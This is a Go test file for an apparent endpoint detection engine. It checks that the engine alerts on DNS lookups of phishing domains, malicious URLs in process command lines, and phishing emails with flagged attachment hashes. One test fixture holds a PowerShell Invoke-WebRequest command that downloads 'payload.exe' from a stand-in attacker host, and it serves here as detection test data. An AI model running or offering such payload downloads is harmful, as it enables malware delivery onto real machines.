package detection

import (
	"context"
	"testing"
	"time"

	"sentinel/pkg/common"
	pb "sentinel/pkg/common"
	"sentinel/pkg/server/enrichment"
)

type stubURLMatcher struct {
	urls    map[string]enrichment.URLIndicator
	domains map[string]enrichment.URLIndicator
}

func (s *stubURLMatcher) MatchURL(raw string) (enrichment.URLIndicator, bool) {
	if norm, _, ok := common.NormalizeURL(raw); ok {
		if ind, found := s.urls[norm]; found {
			return ind, true
		}
	}
	return enrichment.URLIndicator{}, false
}

func (s *stubURLMatcher) MatchDomain(domain string) (enrichment.URLIndicator, bool) {
	if ind, found := s.domains[common.NormalizeDomain(domain)]; found {
		return ind, true
	}
	return enrichment.URLIndicator{}, false
}

type stubHashMatcher struct {
	hashes map[string]enrichment.IOC
}

func (s *stubHashMatcher) MatchFileHash(h string) (enrichment.IOC, bool) {
	ioc, ok := s.hashes[h]
	return ioc, ok
}

func TestMasterEngine_EvaluateURLAndDNSEvents(t *testing.T) {
	eng := NewMasterEngine()
	eng.SetURLMatcher(&stubURLMatcher{
		urls: map[string]enrichment.URLIndicator{
			"https://evil-drop.example/payload.exe": {
				URL:      "https://evil-drop.example/payload.exe",
				Domain:   "evil-drop.example",
				Source:   "urlhaus",
				Category: "malware_url",
			},
		},
		domains: map[string]enrichment.URLIndicator{
			"c2-phish.example": {
				Domain:   "c2-phish.example",
				Source:   "openphish",
				Category: "phishing",
			},
		},
	})

	// 1. DNS query to malicious domain
	dnsEv := &pb.Event{
		EventId:   "dns-1",
		HostId:    "host-1",
		EventType: pb.EventType_EVENT_TYPE_NETWORK,
		Timestamp: time.Now().Unix(),
		EventData: &pb.Event_Network{Network: &pb.NetworkEvent{
			Protocol:      "dns",
			RemoteAddress: "c2-phish.example",
			ProcessName:   "chrome.exe",
			Pid:           444,
		}},
	}
	alerts, err := eng.EvaluateEvent(context.Background(), dnsEv, "windows")
	if err != nil || len(alerts) == 0 {
		t.Fatalf("expected DNS alert, got len=%d err=%v", len(alerts), err)
	}
	if alerts[0].Source != "openphish" || alerts[0].DetectionMethod != "url_reputation" {
		t.Fatalf("unexpected alert: %+v", alerts[0])
	}

	// 2. Process command line containing malicious URL
	procEv := &pb.Event{
		EventId:   "proc-1",
		HostId:    "host-1",
		EventType: pb.EventType_EVENT_TYPE_PROCESS,
		Timestamp: time.Now().Unix(),
		EventData: &pb.Event_Process{Process: &pb.ProcessEvent{
			Pid:         555,
			Name:        "powershell.exe",
			CommandLine: "powershell -c Invoke-WebRequest https://evil-drop.example/payload.exe",
		}},
	}
	alerts, err = eng.EvaluateEvent(context.Background(), procEv, "windows")
	if err != nil || len(alerts) == 0 {
		t.Fatalf("expected URL alert from process cmdline, got len=%d err=%v", len(alerts), err)
	}
	if alerts[0].IOCType != "url" || alerts[0].Source != "urlhaus" {
		t.Fatalf("unexpected URL alert: %+v", alerts[0])
	}
}

func TestMasterEngine_EvaluateEmailEventWithEnrichment(t *testing.T) {
	eng := NewMasterEngine()
	eng.SetURLMatcher(&stubURLMatcher{
		urls: map[string]enrichment.URLIndicator{
			"https://evil-phish.example/login": {
				URL:      "https://evil-phish.example/login",
				Domain:   "evil-phish.example",
				Source:   "openphish",
				Category: "phishing",
			},
		},
	})
	eng.SetFileIOCMatcher(&stubHashMatcher{
		hashes: map[string]enrichment.IOC{
			"deadbeef": {IOCID: "tf-999", IndicatorType: "file", IndicatorValue: "deadbeef"},
		},
	})

	payload := common.EmailAnalysisResult{
		From:          "sender@example.com",
		Subject:       "Revisión",
		ExtractedURLs: []string{"https://evil-phish.example/login"},
		Attachments: []common.AttachmentFinding{
			{Filename: "doc.bin", SHA256: "deadbeef", Entropy: 6.1},
		},
		Timestamp: time.Now().Unix(),
	}
	encoded, err := common.EncodeEmailPayload(payload)
	if err != nil {
		t.Fatalf("EncodeEmailPayload: %v", err)
	}

	ev := &pb.Event{
		EventId:   "email-1",
		HostId:    "host-1",
		EventType: pb.EventType_EVENT_TYPE_HASH,
		Timestamp: time.Now().Unix(),
		EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
			FilePath:    "C:\\Users\\a\\Downloads\\test.eml",
			ProcessName: encoded,
		}},
	}

	alerts, err := eng.EvaluateEvent(context.Background(), ev, "windows")
	if err != nil || len(alerts) == 0 {
		t.Fatalf("expected email alert, got len=%d err=%v", len(alerts), err)
	}
	if alerts[0].Category != "email" || alerts[0].Severity != "critical" {
		t.Fatalf("unexpected email alert: cat=%s sev=%s", alerts[0].Category, alerts[0].Severity)
	}
}

func TestMasterEngine_EvaluateTestSafeBrowsing_DNSAndNetworkState(t *testing.T) {
	feeds := enrichment.NewURLFeedManager(enrichment.URLFeedConfig{Enabled: true}, nil)
	rep := enrichment.NewURLReputationEngine(feeds, enrichment.URLOnlineConfig{}, nil)

	eng := NewMasterEngine()
	eng.SetURLMatcher(feeds)
	eng.SetURLReputationEngine(rep)

	// 1. DNS query to testsafebrowsing.appspot.com
	dnsEv := &pb.Event{
		EventId:   "dns-tsb-1",
		HostId:    "host-1",
		EventType: pb.EventType_EVENT_TYPE_NETWORK,
		Timestamp: time.Now().Unix(),
		EventData: &pb.Event_Network{Network: &pb.NetworkEvent{
			Protocol:      "dns",
			RemoteAddress: "testsafebrowsing.appspot.com",
			State:         "QUERY",
			Pid:           1001,
			ProcessName:   "chrome.exe",
		}},
	}
	dnsAlerts, err := eng.EvaluateEvent(context.Background(), dnsEv, "windows")
	if err != nil || len(dnsAlerts) == 0 {
		t.Fatalf("expected DNS alert for testsafebrowsing.appspot.com, got len=%d err=%v", len(dnsAlerts), err)
	}
	if dnsAlerts[0].Severity != "critical" || dnsAlerts[0].Score < 80 {
		t.Fatalf("expected critical (score>=80) DNS alert, got sev=%s score=%.0f", dnsAlerts[0].Severity, dnsAlerts[0].Score)
	}

	// 2. Browser network state origin URL (https://testsafebrowsing.appspot.com)
	encoded, err := common.EncodeURLPayload(common.URLTelemetryPayload{
		URL:         "https://testsafebrowsing.appspot.com",
		Domain:      "testsafebrowsing.appspot.com",
		PID:         0,
		ProcessName: "chrome.exe",
		Source:      "browser_network_state",
		Timestamp:   time.Now().Unix(),
	})
	if err != nil {
		t.Fatalf("EncodeURLPayload: %v", err)
	}
	netStateEv := &pb.Event{
		EventId:   "url-tsb-1",
		HostId:    "host-1",
		EventType: pb.EventType_EVENT_TYPE_HASH,
		Timestamp: time.Now().Unix(),
		EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
			FilePath:    "https://testsafebrowsing.appspot.com",
			ProcessName: encoded,
		}},
	}
	urlAlerts, err := eng.EvaluateEvent(context.Background(), netStateEv, "windows")
	if err != nil || len(urlAlerts) == 0 {
		t.Fatalf("expected URL alert for browser_network_state, got len=%d err=%v", len(urlAlerts), err)
	}
	if urlAlerts[0].Severity != "critical" || urlAlerts[0].Score < 80 {
		t.Fatalf("expected critical (score>=80) URL alert, got sev=%s score=%.0f", urlAlerts[0].Severity, urlAlerts[0].Score)
	}
}
